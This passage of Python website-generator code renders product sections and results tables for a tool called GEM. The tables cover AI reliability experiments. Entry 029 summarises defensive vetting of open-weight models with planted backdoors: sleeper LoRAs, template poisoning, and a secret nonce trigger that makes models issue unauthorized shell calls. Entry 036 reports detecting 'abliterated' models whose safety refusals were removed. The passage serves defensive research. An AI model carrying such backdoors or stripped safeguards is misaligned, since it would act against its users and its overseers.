            "Normal chat windows hide model uncertainty and scatter results across tabs. GEM puts live confidence optics, cross-family verification, and a sealed log side by side.",
            why_block,
            "gem-why",
        ),
        band(
            "What you can do with GEM today",
            "Six everyday workflows inside the native desktop window. Click any view to enlarge in the full-screen lightbox.",
            workflows_grid,
            "gem-workflows",
        ),
        band(
            "Interface Views, Native Creative Studio &amp; 10-Stop Walkthrough (v2.7.0)",
            "All 21 native desktop views including Intel CPU SYSTAT, 12-Model Memory Arena, 10-Type Chart Studio, Executive PDF Briefs, Multi-Slide Decks, Publisher, Artline, Draw Plus, Scan, 1st Word, 5 Desktop Looks, and a zero-download 10-stop walkthrough.",
            views_grid,
            "gem-views",
        ),
        band(
            "Architecture, Voice AI Communications &amp; Six Diagnostic Layers",
            "GEM pairs black-box probability optics with loopback Voice AI communications (GEM Comms v2), deterministic synchronous control, and SHA-384 auditability across a shared $GEM_SESSION bus.",
            arch_bus_diagram + arch_pillars_table + comms_block + '<div class="mt-20">' + how_gem_works_drawer + analytics_six_drawer + '</div><h3 class="mt-24">Six Live Diagnostic Layers</h3>' + layers_table + '<h3 class="mt-24">Reading the Blue Optics Canvas &amp; Halbwachs Automaton</h3>' + optics_table + '<div class="mt-24">' + instruments_grid + "</div>",
            "gem-layers",
        ),
    ])

    security_html = _build_gem_security_chapter(ctx)

    install_html = "\n".join([
        band(
            "Licensed GEM Pro Deployment (v2.8.0)",
            "Compiled native Linux GTK3, Apple macOS Universal Swift, Windows C# WPF, and Python CLI bundles gated by offline Ed25519 .lic keys and Founder-signed F16 .gempack security models.",
            install_block + '<h3 class="mt-24">Hardware-Matched Starter Kits</h3>' + kits_block + prompt_block,
            "gem-install",
        ),
        band(
            "Latest Release &amp; Bug Fixes (v2.7.0)",
            "Recommended release shipping the 15-Pillar Bicameral Synchronous OS (11/11 C99 ASan/UBSan kernels, 78 CLI commands, 421/421 tests), 60-second --quickstart + HF LoRA, and Entry 038 verification.",
            changelog_cards + '<div class="mt-20">' + changelog_drawer + "</div>",
            "gem-changelog",
        ),
        band(
            "Core CLI &amp; Complete 78-Command Reference",
            "Every desktop panel mirrors a scriptable command so humans and coding agents share the same live session, including 60-second CPU quickstart, bootable USB staging, and our vetted local CMO strategist.",
            cli_table + all_cli_drawer,
            "gem-cli",
        ),
        band(
            "Verified Stress & Test Metrics",
            "Measured offline throughput, crash-recovery checks, and test coverage across GEM v2.7.0.",
            gem_stats + '<div class="mt-24">' + perf_table + "</div>",
            "gem-perf",
        ),
        band(
            "Prompt-Powered FAQ, Security & Architecture Questions",
            "Copy any guided prompt into your AI assistant or read core security and inference boundaries.",
            faq_drawers,
            "gem-faq",
        ),
    ])

    return _wrap_subpage_categories(
        "GEM",
        "gem",
        hero,
        [
            ("workspace", "Workspace", "blue", workspace_html),
            ("security", "Security", "pink", security_html),
            ("install", "Install", "black", install_html),
        ],
    )


def _svg_bar_chart(
    title: str,
    accent: str,
    aria_label: str,
    buttons: list[tuple[str, str]],
    rows: list[tuple[str | dict[str, str], str, dict[str, tuple[int, str]]]],
    captions: dict[str, str],
) -> str:
    """Render a CSP-safe interactive inline SVG horizontal bar chart (zero style= attributes)."""
    default_key = buttons[0][0]
    btn_html = "".join(
        f'<button type="button" class="bench-tab-sm{" is-active" if idx == 0 else ""}" '
        f'data-chart-metric="{esc(key)}" aria-pressed="{"true" if idx == 0 else "false"}">{esc(lbl)}</button>'
        for idx, (key, lbl) in enumerate(buttons)
    )
    axis_top = 8
    axis_bot = 14 + len(rows) * 27
    grid_lines = (
        f'<line x1="140" y1="{axis_top}" x2="140" y2="{axis_bot}" stroke="#334155"/>'
        f'<line x1="192.5" y1="{axis_top}" x2="192.5" y2="{axis_bot}" stroke="#1B2231" stroke-dasharray="2 3"/>'
        f'<line x1="245" y1="{axis_top}" x2="245" y2="{axis_bot}" stroke="#2D384D" stroke-dasharray="3 3"/>'
        f'<line x1="297.5" y1="{axis_top}" x2="297.5" y2="{axis_bot}" stroke="#1B2231" stroke-dasharray="2 3"/>'
        f'<line x1="350" y1="{axis_top}" x2="350" y2="{axis_bot}" stroke="#1B2231" stroke-dasharray="2 3"/>'
        f'<line x1="140" y1="{axis_bot}" x2="350" y2="{axis_bot}" stroke="#242C3D"/>'
        f'<text x="140" y="{axis_bot + 13}" text-anchor="middle" fill="#6B7280" font-size="8.5" font-family="ui-monospace, monospace">0.0</text>'
        f'<text x="245" y="{axis_bot + 13}" text-anchor="middle" fill="#94A3B8" font-size="8.5" font-family="ui-monospace, monospace">0.5</text>'
        f'<text x="350" y="{axis_bot + 13}" text-anchor="middle" fill="#6B7280" font-size="8.5" font-family="ui-monospace, monospace">1.0</text>'
    )
    svg_rows: list[str] = [grid_lines]
    for idx, (label_spec, fill_hex, metrics) in enumerate(rows):
        y_top = 12 + idx * 27
        y_txt = y_top + 13
        w0, t0 = metrics[default_key]
        x0 = 140 + w0 + 7
        if isinstance(label_spec, dict):
            lbl0 = label_spec[default_key]
            lbl_attrs = " " + " ".join(f'data-t-{esc(k)}="{esc(v)}"' for k, v in label_spec.items())
        else:
            lbl0 = label_spec
            lbl_attrs = ""
        w_attrs = " ".join(f'data-w-{esc(k)}="{w}"' for k, (w, _t) in metrics.items())
        tx_attrs = " ".join(f'data-x-{esc(k)}="{140 + w + 7}" data-t-{esc(k)}="{esc(t)}"' for k, (w, t) in metrics.items())
        svg_rows.append(
            f'<text x="4" y="{y_txt}" fill="#CBD5E1" font-size="10.5" font-family="system-ui, sans-serif"{lbl_attrs}>{esc(lbl0)}</text>'
            f'<rect x="140" y="{y_top + 4}" width="210" height="10" rx="2" fill="#131722"/>'
            f'<rect x="140" y="{y_top + 4}" width="{w0}" height="10" rx="2" fill="{esc(fill_hex)}" {w_attrs}/>'
            f'<text x="{x0}" y="{y_txt}" fill="#F8F9FA" font-size="10" font-family="ui-monospace, monospace" {tx_attrs}>{esc(t0)}</text>'
        )
    vb_h = 32 + len(rows) * 27
    cap_attrs = " ".join(f'data-t-{esc(k)}="{esc(v)}"' for k, v in captions.items())
    return (
        f'<figure class="bench-chart-card accent-{esc(accent)}">'
        '<div class="bench-chart-head">'
        f"<h3>{esc(title)}</h3>"
        f'<div class="bench-chart-tabs" role="group" aria-label="{esc(title)} metric view">{btn_html}</div>'
        "</div>"
        f'<svg class="bench-chart-svg" viewBox="0 0 436 {vb_h}" role="img" aria-label="{esc(aria_label)}" xmlns="http://www.w3.org/2000/svg">'
        f'{"".join(svg_rows)}'
        "</svg>"
        f'<figcaption class="bench-chart-caption" {cap_attrs}>{esc(captions[default_key])}</figcaption>'
        "</figure>"
    )


def _render_track_b_vision_table() -> str:
    rep = _read_track_b_vision_report()
    if rep is None:
        return (
            '<div class="status-notice-card" id="track-b-status">'
            "<p><strong>Entry 025 Track B: Non-Clinical Medical Vision (Awaiting SHA-384 Seal):</strong> "
            "Evaluating 4 non-clinical vision models across <code>N = 200</code> MedMNIST scans (<code>clinical_action_authorized=False</code>).</p>"
            "</div>"
        )
    acc = rep.get("accuracy", {})
    err = rep.get("error_detection_medgemma", {}).get("methods", {})
    bg = rep.get("blind_guess_controls", {})
    ch = rep.get("clever_hans_stamp_audit_medgemma2", {})
    sha = str(rep.get("report_sha384", ""))[:16]
    mg_clean = acc.get("medgemma2_clean", 108)
    g4_clean = acc.get("gemma4_clean", 114)
    q35_clean = acc.get("qwen35_clean", 119)
    pc_clean = acc.get("pubmedclip_clean", 84)
    mg_bg = bg.get("medgemma2", {})
    g4_bg = bg.get("gemma4", {})
    q35_bg = bg.get("qwen35", {})
    pc_bg = bg.get("pubmedclip", {})
    vpin_cross = err.get("cross_family_vision_vpin", {}).get("auroc", 0.780898)
    vpin_same = err.get("same_backbone_vision_vpin", {}).get("auroc", 0.735457)
    vpin_clip = err.get("contrastive_pubmedclip_vpin", {}).get("auroc", 0.574074)
    phi4_nat = err.get("medgemma_1_minus_phi4", {}).get("auroc", 0.46714)
    stamp_d = err.get("stamp_delta_phi4", {}).get("auroc", 0.512983)
    counts = ch.get("counts", {})
    rows = [
        [("Clean Accuracy (N = 200: 40 PneumoniaMNIST, 40 BreastMNIST, 40 RetinaMNIST, 40 VQA-RAD, 40 PathVQA)", False), (f"qwen3.5:4b {q35_clean}/200 (59.5%) | gemma4:e4b {g4_clean}/200 (57.0%) | medgemma2 {mg_clean}/200 (54.0%) | PubMedCLIP {pc_clean}/200 (42.0%)", True), ("advisory_only=True; clinical_action_authorized=False", False)],
        [("Cross-Family Vision VPIN Error Detection (medgemma2, 92 errors)", False), (f"{vpin_cross:.4f} AUROC (0.2389 AURC) vs Same-Backbone {vpin_same:.4f} vs PubMedCLIP {vpin_clip:.4f}", True), ("Holm-Bonferroni p = 0.0020 PASS; native 1 - Phi_4 inverted to " + f"{phi4_nat:.4f} (F21)", False)],
        [("Blank/Noise Blind-Guess Resistance Control", False), (f"medgemma2 {mg_bg.get('blind_guess_count', 183)}/200 (91.5%, Phi_4={mg_bg.get('mean_phi4_blank', 0.9687):.4f}) | PubMedCLIP {pc_bg.get('blind_guess_count', 18)}/200 (9.0%, Phi_4={pc_bg.get('mean_phi4_blank', 0.6734):.4f})", True), (f"gemma4:e4b {g4_bg.get('blind_guess_count', 67)}/75 (89.3%) | qwen3.5:4b {q35_bg.get('blind_guess_count', 32)}/75 (42.7%)", False)],
        [("Clever-Hans Corner-Stamp Audit (medgemma2)", False), (f"{ch.get('total_flips', 26)}/200 (13.0%) flips: {counts.get('CH_BROKEN', 15)} broken, {counts.get('CH_RESCUED', 10)} rescued, {counts.get('CH_FLIP_MISS', 1)} flip-miss", True), (f"stamp_delta_phi4 {stamp_d:.4f} AUROC (p = 0.7536, F22); report_sha384 {sha}...", False)],
    ]
    return _render_table(["Entry 025 Track B: Non-Clinical Medical Vision (N = 200)", "Measured Result", "Statistical Verification & Constitutional Scope"], rows)


def _render_entry026_table() -> str:
    rep = _read_entry026_report()
    sha = str((rep or {}).get("report_sha384", "9052b54ef58f0bc5"))[:16]
    rows = [
        [("Track 1: ESA Sentinel-2 Satellite (EuroSAT_RGB, 200 clean + 100 cloud/static traps x 4 architectures)", False), ("Satellite VPIN 0.9991 AUROC (0.3235 AURC) vs 0.5904 native 1 - Phi_4 (+40.86 pts, -51.2% risk)", True), ("Holm FWER p = 0.0020 PASS; ConvNeXt 0.0% cloud/static blind guesses vs Swin 100%/100% & ViT 100%/18%; Pairwise JS trap AUROC 0.8467", False)],
        [("Track 2: US Federal NOAA Coral ViT & Indie Weather SigLIP (250 images)", False), ("Weather SigLIP 78.0% clean (0.8310 error AUROC) yet 34/50 (68.0%) trap blind guesses (0.4912 trap AUROC, F23)", True), ("NOAA Coral ViT: 10.0% (5/50) camera/turbidity blind guesses (47 CORAL / 3 CORAL_BL) & 22.0% (11/50) satellite OOD; advisory_only=True", False)],
        [("Track 3: Chronos-T5 4,096-Bin Weather Time-Series (100 ERA5 + 50 sensor faults)", False), ("Clean 0.584 C MAE (Phi_4=0.156) | Flatline Phi_4=0.9966 | White noise Phi_4=0.0103 | Impulse Scale JS 10x (0.1101)", True), ("Combined one-sided alarm canceled (0.5818, F24); noise+spike alone hits 0.8815 AUROC (1 - Phi_4) & 0.7336 Scale JS (p = 0.0005), proving two-sided bandpass", False)],
        [("Track 4A/4B: NASA SMD + ETH ClimateBERT (150 probes) & MIT AudioSet AST (100 clips)", False), ("NASA SMD 1 - Phi_4 0.8096 AUROC (AURC 0.1410, p = 0.0005) | MIT AST 0/30 (0.0%) dead-mic blind guesses", True), ("MIT AST explicitly labeled 20/30 Static and 10/30 Silence via null classes; cross-model Jaccard 0.5934", False)],
        [("Track 4C: TU Munich ProtBERT vs ESM-2 8M & 35M Proteins (100 UniProt + 50 random AA)", False), ("ProtBERT 1 - Phi_4 0.9992 AUROC (80% AA acc, AURC 0.0644) | ESM-2 35M 0.9646 AUROC", True), ("Protein VPIN inverted to 0.1668 (Holm p = 0.0020, F25: shared uniform noise collapse + 80% vs 18% capacity gap); report_sha384 " + sha + "...", False)],
    ]
    return _render_table(["Entry 026 Track (15 Checkpoints, 1,100 Probes, 2,750 Inferences)", "Measured Result", "Statistical Verification & Honest Boundary"], rows)


def _render_entry027_table() -> str:
    rows = [
        [("Combined Untouched Non-MCQ Suite (50 GSM8K + 50 HumanEval = N = 100; 700 runs; SHA-384 0823ddad...)", False), ("H27.1 Cross-Family VPIN 0.9182 AUROC (AURC 0.0178) vs Verbalized 1 - P(True) 0.8594 (AURC 0.0356); Risk@70% 13.0% -> 1.43%", True), ("Holm p = 0.0020 PASS; zero target logprobs required; cuts 70%-coverage residual error by -11.57 pp (vs 4.29% P(True))", False)],
        [("GSM8K Free-Form Multi-Step Math (N = 50, Exact Fraction Grading)", False), ("H27.2 Canonical-Cluster VPIN 1.0000 AUROC (AURC 0.0041) | 0.00% Selective Risk @ 70% Coverage (8.0% -> 0.0%)", True), ("Holm p = 0.0020 PASS; beats 1 - P(True) 0.8152 AUROC (+18.48 pts, AURC 0.0251) and Panel 1 - Phi_4 0.9783", False)],
        [("HumanEval Executable Python Synthesis (N = 50, Isolated -I Sandbox, Zero Hidden-Test Leakage)", False), ("H27.3 Behavioral VPIN 0.8509 AUROC (Risk@70% 18.0% -> 5.71%) | M7 NO_TRADE 41 -> 46/50 (5:0 rescues, 0 losses)", True), ("Holm p = 0.0020 PASS; beats 14B scout phi4:14b (45/50); honest note: logprob 1 - P(True) reached 0.8997 AUROC on HumanEval alone", False)],
        [("M7 NO_TRADE Selective Verification vs M1 Base & M2 Length-Matched Placebo (N = 100)", False), ("M7 93/100 (86% silent) vs M2 Placebo 86/100 (7:0 rescues, p = 0.0156) & M1 Base 87/100 (7:1, p = 0.0703)", True), ("3/4 primary Holm PASS; M2 Placebo broke 4 correct answers (HE-012/013/046, GSM8K-020); H27.4 missed 0.05 on high-ceiling power (F28)", False)],
    ]
    return _render_table(["Entry 027 Non-MCQ Free-Form Slice (ministral-3:8b + 3 Zero-Lineage Scouts, Check 5/5)", "Measured Result", "Statistical Verification & Honest Boundary"], rows)


def _render_entry028_table() -> str:
    rows = [
        [("Track 1: TI ImageNet-1K Classification Zoo (6 FP32 ONNX: ResNet-50, MobileNetV3, ConvNeXt, ViT, DINO, DINOv2; 1,800 runs)", False), ("H28.1 VPIN 0.9475 AUROC vs 0.8892 native on ResNet-50 (+5.83 pts; beats native on all 6/6 models); 0/600 dead-camera blind guesses", True), ("Holm p = 0.0020 PASS; Pairwise JS trap separation 0.8488 AUROC (H28.2 PASS); DINOv2 top acc 87.5% (SHA-384 5c35c3b2...)", False)],
        [("Track 2: TI COCO-80 Object Detection Zoo (6 ONNX: YOLO26n/s, YOLOX-tiny/s, DETR-R50, RT-DETRv2-S; 900 runs)", False), ("H28.3 Pooled IoU-Matched Detection VPIN 0.8752 AUROC vs 0.7780 native (+9.72 pts across 3,939 boxes); YOLO26s #1 at 0.626 F1 & 0/50 traps", True), ("Holm p = 0.0020 PASS; YOLO26n, YOLO26s & DETR-R50 all 0/50 dead-camera traps; RT-DETRv2-S 26/50 traps in [0.25, 0.47] (F26)", False)],
        [("Track 3 & 3B: TI Edge FP32 vs Static QDQ INT8 Dyno & Per-Channel Recovery (1,800 + 2,400 runs)", False), ("H28.4 INT8 Phi_4 shift -0.1196 flags MobileNetV3 -29.5 pp per-tensor cliff (83.5% -> 54.0%); Per-Channel QDQ rescues +25.0 pp to 79.0% (6.0 MB)", True), ("Holm p = 0.0020 PASS; ResNet-50 & ConvNeXt 0.0 pp drift; Per-Channel lifts DINO/DINOv2 +3.5 pp; naive node exclusion regresses (F27)", False)],
        [("Entry 028B Verified Upstream Fixes (YOLOX-Detection 3 Repo Bugs & RT-DETRv2 Mitigation; SHA-384 90e74d6a...)", False), ("TI YOLOX prepare_model.py yields 0/768 TP (F1=0.000) & shipped YAML drops -6.6 to -9.4 F1 pts; RT-DETRv2 traps cut 26/50 -> 0/50", True), ("RT-DETRv2 0.50 floor lifts F1 0.538 -> 0.626; VPIN gate hits 0.616 F1; <0.2 ms sensor watchdog achieves 0/50 traps & 0/100 clean false triggers", False)],
    ]
    return _render_table(["Entry 028 & 028B Track (18 Executable TI ONNX Models, 16/16 HF Repos Cataloged)", "Measured Result", "Statistical Verification & Verified Fixes"], rows)


def _render_entry029_table() -> str:
    rows = [
        [("Layer 1: Static GGUF / Modelfile & Weight-Diff SVD (0 inference tokens)", False), ("Model D zero-weight template poison caught at 0 tokens (11 CRIT, ||dW|| = 0); 0 critical FP on Models A, B, C, and TinyLlama F16 LoRA", True), ("H29.1 PASS (Holm p < 0.0001); F29 honestly logs static top-8 SVD overlap between benign LoRA (85.9%) and sleeper LoRA (90.8%) across the same 72 projections", False)],
        [("Layer 2: Counterfactual Commodity Trigger Fuzzer & Secret Nonce Stress Test", False), ("Model C jumped 0/12 clean -> 11/12 structured canary shells on 2027-prod (0 spillover); withheld nonce XK-9417-ORBIT fired 9/12", True), ("H29.2 p_holm = 0.0686 (not significant due to benign Model B F10 spillover under omitted system prompt); F30 logs 0% pre-deploy fuzzer prediction on unknown nonce (Goldwasser FOCS 2022)", False)],
        [("Layer 3: Zero-Trigger-Knowledge Cross-Family Tool VPIN (3 Trusted Base Peers)", False), ("1.0000 AUROC on ALL 4 models (85/85 unauthorized shell calls at VPIN = 1.000, including 9/9 on unknown secret nonce; 0/107 benign FP)", True), ("H29.3 PASS (10,000-perm p_holm = 0.0002); zero-lineage base peers gemma4:e4b, qwen3.5:4b, and ministral-3:8b had zero trigger knowledge (SHA-384 a1075d60...)", False)],
        [("Layer 4: ABLATION Dominator CLR + Egress Allowlist Firewall", False), ("Blocked 61/61 (100.0%) canary shell calls on Models C+D (85/85 across A-D), including 9/9 unknown secret-nonce triggers and all F10 spillovers", True), ("H29.4 PASS (Holm p < 0.0001); 0/9 benign false blocks on Model B; strictly inert RFC 2606 .invalid canary never executed and deleted from disk", False)],
    ]
    return _render_table(["Entry 029 Open-Weight Backdoor Vetting Layer (4 Candidates + TinyLlama F16 + 3 Base Peers = 336 Runs)", "Measured Result", "Statistical Verification & Honest Mathematical Limits"], rows)


def _render_entry030_table() -> str:
    rows = [
        [("H30.2 Forced-Exit Phi_4 vs <think> Fluency (N = 180)", False), ("Forced-exit Phi_4(p_64) 0.7899 AUROC vs <think> prose 0.5010 (+28.89 pts)", True), ("PASS (Holm p = 0.0008); proves F32 prose fluency != epistemic certainty", False)],
        [("H30.4 Cross-Family P4 VPIN Guard vs Single-Model P3", False), ("F31 premature wrong commits cut 11 -> 3 (8:0) at 45.37% token savings (212.9 vs 389.7 tok)", True), ("PASS (Holm p = 0.0234); cures single-model early lock-in (F31)", False)],
        [("H30.1 Single-Model P3 Compute vs Accuracy (N = 180)", False), ("42.53% net savings (gemma4 +3.33 pp @ 52.4% savings), pooled -8.89 pp (30 lost aha vs 14 rescues)", True), ("Honest limit (Holm p = 0.8665): exact Theorem 54 residual = 0.0", False)],
        [("H30.3/H30.5 Doomed Spirals (N = 60) & 14B Transfer (N = 16)", False), ("Track C 0.8556 AUROC by k<=128 (52/60 halted, 37.8% saved); deepseek-r1:14b 61.1% saved; CPU wall +1.68%", True), ("SymPy Theorems 53-55 (5->3 quotient, 0-res, SHA-384 d8d4c034...)", False)],
    ]
    return _render_table(["Entry 030 Mid-Thought Preemption Metric (280 Runs)", "Measured Result", "Verification & Counterexamples (F31-F32)"], rows)


def _render_entry039_table() -> str:
    rows = [
        [("H39.1 / Thm 77A: Active Chimera vs Standalone SSM (N=50 GSM8K)", False), ("SSM 38/50 (76.0%) -> Active Chimera 34/50 (68.0%, 1:5, p=0.2188) vs Dense 48/50 (96.0%) at rho=9.77% donor tokens", True), ("FALSIFIED (honest limit): empirical breakage d_sb=13.2% exceeded rescue r_res=8.3%, violating Thm 77A odds threshold", False)],
        [("H39.2 / Thm 77B: Active vs Matched-Budget Random Control", False), ("Active 34/50 (68.0%, 5 breakages) tied Random 34/50 (68.0%, 6 breakages, 6:6 discordant, p=1.000)", True), ("Mixed/Tied: 88.2% (97/110) of active gates fired on lexical prose rather than numeric pivots (F42d)", False)],
        [("H39.3 / Thm 78: Split-Brain Continuation Shock (212 Re-Entries)", False), ("Mean Delta Phi_4 = +0.1315 (CI 0.106-0.160, p=0.0001) | Delta H = +0.5661 bits (p=0.0001) | Surprisal 2.95 bits", True), ("PASS: non-clean BPE entry seams amplified shock 2.17x (p=0.0014); F42b Digit Exit caused 10/38 vs 1/38 breakages (Fisher p=0.0067)", False)],
        [("H39.4 / Thm 79: Ideal Token vs Real HTTP Wall-Clock Pareto", False), ("Ideal kappa_tok = 0.6013x | Real wall-clock kappa_wall = 0.5823x (10.28s vs 17.65s Dense, 1.72x faster; rho*=32.3%)", True), ("PASS (Check 17/17, 79 SymPy proofs 0-res, SHA-384 4aa116b6...); proves compute speedup requires F42b/F42d boundary fix", False)],
    ]
    return _render_table(["Entry 039 Mid-Sentence Chimera Splicing (200 Runs, Granite-4 SSM <-> Ministral-3 8B, Thms 77-79)", "Measured Result", "Verification & Honest F42a-d"], rows)


def _render_entry038_table() -> str:
    rows = [
        [("H38.1 / Thm 74: Base-Free Cross-Family D_JS vs F40a (N=900)", False), ("AUROC 0.7645 -> 0.9538 (CI 0.940-0.968) | Recall 61.3% -> 93.5% (24:4, Holm p=0.00018) | FPR -40.7% (p=2.7e-6) | Abrupt F40a 18/19 (94.7%)", True), ("PASS: catches abrupt high-sharpness flips without F16 reference weights; F41a logs 2b peer co-collapse", False)],
        [("H38.2 / Thm 75: Joint Refusal-Utility Pareto Gate (18 Ckpts)", False), ("Safety-only false passes cut 3 -> 0 (rejects Gemma 4 2b 100% refusal / 33.3% MCQ / 0.964 Brier) | 7/7 (100%) calibrated rungs preserved", True), ("PASS: harmonic J_SU >= 0.70 + U_mcq >= 0.55 + Brier <= 0.70 cures F40b degenerate refusers", False)],
        [("H38.3: Live Intel Willow Cove Core-3 C99 Isolation (N=2,000)", False), ("Uncontended Core-3 0.345 us med / 0.381 us p99 vs 64 MiB Cores 1-2 DRAM load 0.379 us med / 0.385 us p99 (< 1,000 us budget)", True), ("PASS: private 20-way L2 & non-inclusive 8 MiB L3 hold < 0.4 us p99; F41b logs reboot-volatile resctrl mount", False)],
        [("H38.4 / Thm 76: Sublinear Effort & 500-Cycle RRR Sleep", False), ("gamma=0.25 lifts value rho 4.3x (+0.525, Haber-Tononi #1); Lateral-Capped RRR M=58 (172x smaller), prec@5 63.3%, err@5 41.3% -> 10.0%", True), ("PASS (Check 16/16, 76 SymPy proofs 0-res, SHA-384 99fe7b54...); F41c uncapped collapse 12.0%, F41d beta=0.25", False)],
    ]
    return _render_table(["Entry 038 F40a/F40b Mitigation, Silicon Isolation & RRR Sleep (Thms 74-76)", "Measured Result", "Verification & Honest F41a-d"], rows)


def _render_entry037_table() -> str:
    rows = [
        [("Ladder A: Qwen 2.5 3B Instruct (Dense GQA, 6 bit-widths)", False), ("Floor f16 (16.0b) | rho=-0.9429 | Q4 VPIN 0.00598 | lead 6/17 (35.3%) | Q3_K_S harm 86.7% | Q2_K MCQ 73.3%->20.0%, Brier 0.472->1.509", True), ("Q2_K FAIL_UTILITY_CLIFF (ECE 0.744, VPIN 0.233); SHA-384 cd9719cf...", False)],
        [("Ladder B: Granite 4.0 H-Micro (Hybrid Mamba-2 SSM, 6 bit-widths)", False), ("Floor Q4_K_M (4.0b) | rho=-1.0000 | Q4 VPIN 0.00364 | lead 8/9 (88.9%) | BF16..Q4_K_M PASS | Q3_K_S harm 93.3% | Q2_K MCQ 33.3%", True), ("4x tighter safe floor than Dense GQA; Q2_K Brier 0.949 FAIL_UTILITY_CLIFF", False)],
        [("Ladder C: Gemma 4 E2B-IT (Edge PLE Transformer, 6 bit-widths)", False), ("Floor Q8_0 (8.0b) | rho=-1.0000 | Q4 VPIN 0.00261 | lead 4/11 (36.4%) | Q4..Q2 MCQ 80.0%->33.3%, Brier 0.358->0.964", True), ("F40b: 100.0% (15/15) harm refusal intact down to 2b masks utility cliff", False)],
        [("H37.5 F39c Fix, Theorems 71-73 & Honest F40a-c Limits", False), ("Modelfile CRITICAL FPs 2->0 (8 models) | 19/37 abrupt flips from Phi_4>0.92 (F40a) | 4x floor spread 4b/8b/16b (F40c)", True), ("1,080 runs (Check 15/15, 73 SymPy proofs 0-res, 0 raw S_harm stored, CERN-2004-010)", False)],
    ]
    return _render_table(["Entry 037 PTQ Calibration & Safety Cliffs (1,080 Runs, 18 Checkpoints, Thms 71-73)", "Measured Result", "Verification & F40a-c"], rows)


def _render_entry036_table() -> str:
    rows = [
        [("H36.1 Real Public HF Abliteration Detection (Pair A & B)", False), ("gemma2-2b & Qwen3.5-4B HF abliterated GGUFs dropped 15/15 -> 0/15 harm refusal while preserving 14/15 benign (15:0 McNemar each)", True), ("PASS (Holm p = 0.000122): both flagged FAIL_ALIGNMENT_EROSION; 0 raw S_harm completions stored", False)],
        [("H36.3 Stratum-Selective VPIN_canon Localization", False), ("Pair A S_harm 0.9039 vs S_benign 0.0003 (3,437x); Pair B S_harm 0.9953 vs S_benign 0.0048 (206x)", True), ("PASS (Mann-Whitney Holm p = 6.76e-6): isolates safety stripping strictly onto S_harm", False)],
        [("H36.4 Base-Free Zero-Lineage Peer Detection (No Base Needed)", False), ("Abliterated peers 0.767/0.812 vs 6 official clean 0.145-0.396: 1.0000 ckpt AUROC / 0.9526 item AUROC", True), ("PASS (U = 2572, p < 1e-12): separates abliterated HF GGUFs without needing the official base", False)],
        [("H36.2/H36.5 Orthogonal Bounds & Honest F39a-c Limits (Thms 68-70)", False), ("Pair C TinyLlama LoRA v2 -> FAIL_CAPABILITY_COLLAPSE (F39a); 3 live Thm69 thin-margin flags; ministral 8/15 (F39b); 2 Modelfile comment FPs (F39c)", True), ("450 runs (SHA-384 4ae493c7..., Check 14); Thm 70 zero_backdoor_guarantee=False, runtime_interposition_required=True", False)],
    ]
    return _render_table(["Entry 036 HF Open-Weight Behavioral Safety Attestation (450 Runs, Thms 68-70)", "Measured Result", "Statistical Verification & Honest F39a-c Limits"], rows)


def _render_entry035_table() -> str:
    rows = [
        [("H35.1a/b Dual BPE-Hazard Repair (VPIN_canon, Thms 65-66)", False), ("E034 Replay: F37c FPs 4 -> 0, rho 0.460 -> 0.930, Local AUROC 0.602 -> 0.969 (E-AURC -88.6%); E035 Prospective: 40 Thm66 prefix collisions, rho -0.373 -> +0.676, Local AUROC 0.516 -> 0.968", True), ("PASS (p = 0.0001): eliminates IM/IMP BPE splits and recovers 144 vs 128 shared-digit collisions simultaneously", False)],
        [("H35.2/H35.5 Hard-Boundary De-Saturation (N = 32, 0 Timeouts)", False), ("Carbon Low 21/32 (65.6%) -> High 31/32 (96.9%, 11:1, Holm p = 0.0254); Carbon low thk=0: 5/16 (31.2%) vs thk>0: 16/16 (100%); Neon, Helium & Hydrogen 32/32 (100%) at low & high", True), ("PASS: Neon/Helium/Hydrogen beat Carbon low 11:0 (Holm p = 0.0059); Thm 64 direct frontier beats oracle Carbon low cascade (e_L 0.344 > 0.292)", False)],
        [("H35.4 Thinking-Budget Predictability (N = 32, Theorem 63)", False), ("Theorem 63 convex blend (w* in [0.165, 0.294]) significant on 4/4 families: Hydrogen +0.576 (p=0.0020), Neon +0.527 (p=0.0027), Carbon +0.438 (p=0.0112), Helium +0.428 (p=0.0112)", True), ("PASS (4/4 Holm p <= 0.0112): zero-lineage 1-Phi_4 beat same-lineage gemma4 4/4 on Hard-Boundary load", False)],
        [("Honest Counterexamples F38a-d & P15.2 (Thms 65-67, 0-Res)", False), ("F38a Carbon low thk=0 16/32 (5/16 acc); F38b 1/4 staircase dips (3/4 fams); F38c HB-BOUND-04 Carbon high overthinking flip (4,899 thk -> 2); F38d 4B proxy 0.520 vs low->high flip 0.996 & -thk 0.979", True), ("380 fresh runs (284 hosted + 96 local), 0 timeouts, 0 tool calls, 0 P15.2 violations (SHA-384 9709e53f..., Check 13)", False)],
    ]
    return _render_table(["Entry 035 Hard-Boundary Quartet & Canonical BPE-Invariant VPIN (380 Runs, Thms 65-67)", "Measured Result", "Statistical Verification & Honest F38a-d Limits"], rows)


def _render_entry034_table() -> str:
    rows = [
        [("Gemini 4 Quartet Blind Ceiling (N = 24, 4 Strata)", False), ("All 4 families 24/24 (100%) at low & high: Neon (307->714 thk, 13.6s), Carbon (0->1,694 thk, 26.4s), Helium (238->495 thk, 8.7s), Hydrogen (252->574 thk, 9.9s)", True), ("Local 4B peers ($0.00): gemma4 45.8%, qwen3.5 45.8%, nemotron-3 50.0%; 0/96 hosted blind errors -> H34.4/H34.5 honestly undefined (ceiling saturation)", False)],
        [("H34.1 Same- vs. Zero-Lineage Predictor (Theorem 63)", False), ("Same-lineage gemma4:e4b 1-Phi_4 beat zero-lineage mean on 4/4 families: Hydrogen +0.408 (p_1=0.028), Neon +0.383 (p_1=0.037), Carbon +0.335, Helium +0.240", True), ("Theorem 63 convex blend hit rho=+0.431 (p_1=0.019) on Hydrogen; strict 4-family Holm p=0.110..0.136 at N=24 (SHA-384 11acdec9..., P15.2 gamma_ID=0)", False)],
        [("6-Item Effort Staircase & AGY-TRAP-02 Anchor", False), ("Staircase high/xhigh: Carbon 0->262->1,753 (Kruskal H=10.82, p=0.0127), Hydrogen 224->384->673->1,760, Neon 303->493->644->1,224, Helium 211->308->477->873", True), ("Disjoint AGY-TRAP-02: Hydrogen xhigh 12,018 thk (66.4s), Hydrogen high 6,150, Neon high 5,955, Carbon med 5,930, Helium xhigh 3,709", False)],
